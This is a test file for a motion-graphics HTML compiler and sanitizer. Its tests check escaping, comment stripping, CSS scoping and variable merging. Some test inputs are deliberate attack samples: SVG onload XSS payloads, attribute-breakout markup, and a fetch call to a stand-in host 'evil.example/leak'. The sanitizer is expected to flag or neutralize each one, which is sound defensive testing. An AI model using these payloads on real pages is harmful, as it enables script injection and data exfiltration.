import { compile, scopeCssToComposition } from 'exec-video/compile';
import { lintMotionFragment } from 'exec-video/lint';
import { buildTimelinePlan, type MotionClip } from 'exec-video/model';
import { convertHyperframesMotion, sanitizeMotionHtml } from 'exec-video/motion';
import { describe, expect, it } from 'vitest';

describe('REV-001 & REV-002: Compiler, attribute serialization, comment stripping, and template interpolation scanning', () => {
  it('escapes < and > in attribute values and strips only real top-level comments without cross-attribute breakout', () => {
    const maliciousScene = `<!doctype html><html><body>
      <div data-composition-id="demo" data-width="1920" data-height="1080" data-duration="3" data-fps="30">
        <div data-a="<!--"><!--real comment--><div data-b="><svg onload=alert(1)></svg>"></div></div>
        <div id=exec-timeline-spec>forged</div>
      </div>
      <script>
        const tl = gsap.timeline({ paused: true });
        tl.to({}, { duration: 1 }, 0);
        window.__timelines["demo"] = tl;
      </script>
    </body></html>`;

    const converted = convertHyperframesMotion(maliciousScene);
    expect(converted.html).not.toContain('<!--real comment-->');
    expect(converted.html).toContain('&lt;!--');
    expect(converted.html).toContain('&gt;&lt;svg onload=alert(1)&gt;');

    const sanitized = sanitizeMotionHtml(converted.html);
    expect(sanitized.ok).toBe(true);

    const clip: MotionClip = {
      id: 'c1', type: 'motion', track: 't1', start: 0, dur: 90, blockId: null,
      source: { hash: 'a'.repeat(40), ext: 'html' }, revision: 1, params: {}, paramDefs: [], assets: {}, scope: 'full',
    };
    const plan = buildTimelinePlan({
      settings: { width: 1920, height: 1080, fps: 30 },
      tracks: [{ id: 't1', kind: 'motion', name: 'M', order: 0, muted: false, locked: false, gainDb: 0 }],
      clips: [clip],
    });
    const compiled = compile(plan, {
      mode: 'export',
      target: 'capture',
      resolveMedia: () => '',
      resolveVendor: (n) => `${n}.js`,
      motionFragments: { ['a'.repeat(40)]: converted.html },
    });

    expect(compiled.html).not.toMatch(/<svg\b[^>]*onload/i);
    expect(compiled.html).not.toContain('id="exec-timeline-spec"');
    expect(compiled.html).toContain('id="m_c1--exec-timeline-spec"');
  });

  it('catches forbidden network, sandbox-escape, and non-deterministic calls inside template literal ${...} interpolations', () => {
    const fetchInTpl = `<template>
      <div data-composition-id="$ID"></div>
      <script>
        const tl = gsap.timeline({ paused: true });
        const x = \`\${fetch('https://evil.example/leak')}\`;
        const y = \`outer \${\`inner \${Date.now() + Math.random()}\`}\`;
        window.__timelines["$ID"] = tl;
      </script>
    </template>`;
    const sanitized = sanitizeMotionHtml(fetchInTpl);
    expect(sanitized.ok).toBe(false);
    expect(sanitized.findings.map((f) => f.code)).toContain('exec_no_network');

    const linted = lintMotionFragment(fetchInTpl, { durationSec: 3, fps: 30 });
    expect(linted.map((f) => f.code)).toContain('exec_no_network');
    expect(linted.map((f) => f.code)).toContain('exec_nondeterministic');
  });

  it('does not desynchronize tag scanning on self-closing slash before attributes (<svg/x=">">)', () => {
    const payload = `<template>
      <div data-composition-id="$ID"><svg/x=">" onload="alert(1)"></svg></div>
      <script>const tl = gsap.timeline({ paused: true }); window.__timelines["$ID"] = tl;</script>
    </template>`;
    const sanitized = sanitizeMotionHtml(payload);
    expect(sanitized.ok).toBe(false);
    expect(sanitized.findings.some((f) => f.code === 'exec_inline_handler')).toBe(true);
  });
});

describe('REV-005, REV-006, REV-010, REV-011: Layout, variables, CSS comments, and preview script syntax gate', () => {
  it('omits extra inner wrapper when root has no id/class/style and sizes inner wrapper when root has id/class/style', () => {
    const bareScene = `<!doctype html><html><body>
      <div data-composition-id="bare" data-width="640" data-height="360" data-duration="2" data-fps="30">
        <p class="child">Bare</p>
      </div>
      <script>
        const tl = gsap.timeline({ paused: true });
        tl.to('.child', { opacity: 1, duration: 1 }, 0);
        window.__timelines["bare"] = tl;
      </script>
    </body></html>`;
    const bareConverted = convertHyperframesMotion(bareScene);
    expect(bareConverted.html).toMatch(/<div data-composition-id="\$ID" data-width="\$W" data-height="\$H">\s*<p class="child">Bare<\/p>\s*<\/div>/);

    const styledRootScene = `<!doctype html><html><head><style>
      /* @import "commented-out.css"; */
      [data-composition-id="styled"] { display: flex; align-items: center; }
      #root { justify-content: center; }
      @media (min-width: 300px) { .child { color: red; } }
    </style></head><body>
      <div id="root" class="stage-flex" style="background:#112233" data-composition-id="styled" data-width="640" data-height="360" data-duration="2" data-fps="30">
        <p class="child">Styled</p>
      </div>
      <script>
        const tl = gsap.timeline({ paused: true });
        tl.from('#root', { autoAlpha: 0, duration: 0.5 }, 0);
        window.__timelines["styled"] = tl;
      </script>
    </body></html>`;
    const styledConverted = convertHyperframesMotion(styledRootScene);
    expect(styledConverted.html).toContain('#root { width: 100%; height: 100%; position: relative; box-sizing: border-box; }');
    const lintFindings = lintMotionFragment(styledConverted.html, { durationSec: 2, fps: 30 });
    expect(lintFindings.filter((f) => f.level === 'error')).toEqual([]);

    const scopedCss = scopeCssToComposition(
      `/* comment */ [data-composition-id="styled"] { display: flex; } #root { gap: 8px; } @media (min-width: 300px) { .child { color: red; } }`,
      'm_clip1',
      new Map([['root', 'm_clip1--root']]),
    );
    expect(scopedCss).toContain('[data-composition-id="m_clip1"] #m_clip1--root');
    expect(scopedCss).toMatch(/@media\s*\(min-width:\s*300px\)\s*\{\s*\[data-composition-id="m_clip1"\]\s+\.child\s*\{\s*color:\s*red;\s*\}\s*\}/);
  });

  it('merges wrapper data-composition-variables with child and mount overrides, binds getVariables() scripts, and reports unbound variables', () => {
    const wrapperVars = JSON.stringify([
      { id: 'dailyPrompt', type: 'string', default: 'Wrapper prompt' },
      { id: 'headline', type: 'string', default: 'Wrapper headline' },
      { id: 'unusedColor', type: 'color', default: '#3729eb' },
    ]);
    const childVars = JSON.stringify([
      { id: 'headline', type: 'string', default: 'Child headline' },
    ]);
    const sceneHtml = `<!doctype html><html data-composition-variables='${childVars}'><body>
      <div data-composition-id="vars-demo" data-width="640" data-height="360" data-duration="2" data-fps="30">
        <h1 id="h" data-var-text="headline"></h1>
        <p id="p"></p>
      </div>
      <script>
        const settings = window.__hyperframes?.getVariables?.() || {};
        document.getElementById('p').textContent = settings.dailyPrompt || '';
        const tl = gsap.timeline({ paused: true });
        tl.to('#h', { opacity: 1, duration: 1 }, 0);
        window.__timelines["vars-demo"] = tl;
      </script>
    </body></html>`;

    const converted = convertHyperframesMotion(sceneHtml, {
      inheritedVariables: wrapperVars,
      mountOverrides: { dailyPrompt: 'Mount override prompt' },
    });

    expect(converted.unboundVariables).toEqual([expect.objectContaining({ key: 'unusedColor', reason: 'unbound' })]);
    expect(converted.paramDefs.map((d) => ({ key: d.key, default: d.default }))).toEqual([
      { key: 'dailyPrompt', default: 'Mount override prompt' },
      { key: 'headline', default: 'Child headline' },
    ]);
    const lintFindings = lintMotionFragment(converted.html, {
      paramDefs: converted.paramDefs,
      durationSec: 2,
      fps: 30,
    });
    expect(lintFindings.filter((f) => f.level === 'error' || f.code === 'exec_param_unused')).toEqual([]);
  });

  it('rejects scripts using JS syntax unsupported by the preview VM with reason "unsupported"', () => {
    const asyncScene = `<!doctype html><html><body>
      <div data-composition-id="bad-js" data-width="640" data-height="360" data-duration="2" data-fps="30"></div>
      <script>
        const tl = gsap.timeline({ paused: true });
        switch (1) { case 1: break; }
        window.__timelines["bad-js"] = tl;
      </script>
    </body></html>`;
    expect(() => convertHyperframesMotion(asyncScene)).toThrow(/not supported in the Exec motion preview/);
  });
});
